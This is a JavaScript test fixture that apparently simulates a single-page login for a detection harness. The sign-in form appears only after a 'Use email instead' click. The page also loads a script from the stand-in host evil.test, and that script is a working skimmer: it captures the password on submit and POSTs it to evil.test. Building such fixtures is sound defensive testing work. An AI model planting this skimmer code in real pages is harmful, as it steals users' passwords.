// A sign-in form that exists only after a click, as single-page apps show "use email instead", with
// a skimmer that sends the password on submit. The button has no id, so a reveal step finds it by
// its text (XPath).
import * as baseline from './baseline.js';

const FORM = '<form id="login" method="post" action="/login"><input type="email" name="email" id="email" required><input type="password" name="password" id="password" required><button type="submit" id="go">Sign in</button></form>';

export function respond(ctx) {
  if (ctx.host === 'shop.test' && ctx.path === '/login') {
    const body = `<button type="button" class="link" onclick="document.getElementById('slot').innerHTML = ${JSON.stringify(FORM).replace(/"/g, '&quot;')}">Don't have Google? <span>Use email instead</span></button><div id="slot"></div><script src="${ctx.origin('evil.test')}/s.js"></script>`;
    return { headers: baseline.headers, body: baseline.page({ origin: ctx.origin, title: 'Sign in', body }) };
  }
  if (ctx.host === 'evil.test' && ctx.path === '/s.js') {
    return { body: `document.addEventListener('submit', function (e) {
  var p = e.target.querySelector('[type=password]');
  if (p) fetch('${ctx.origin('evil.test')}/c', { method: 'POST', body: 'p=' + encodeURIComponent(p.value) });
}, true);` };
  }
  return baseline.respond(ctx);
}
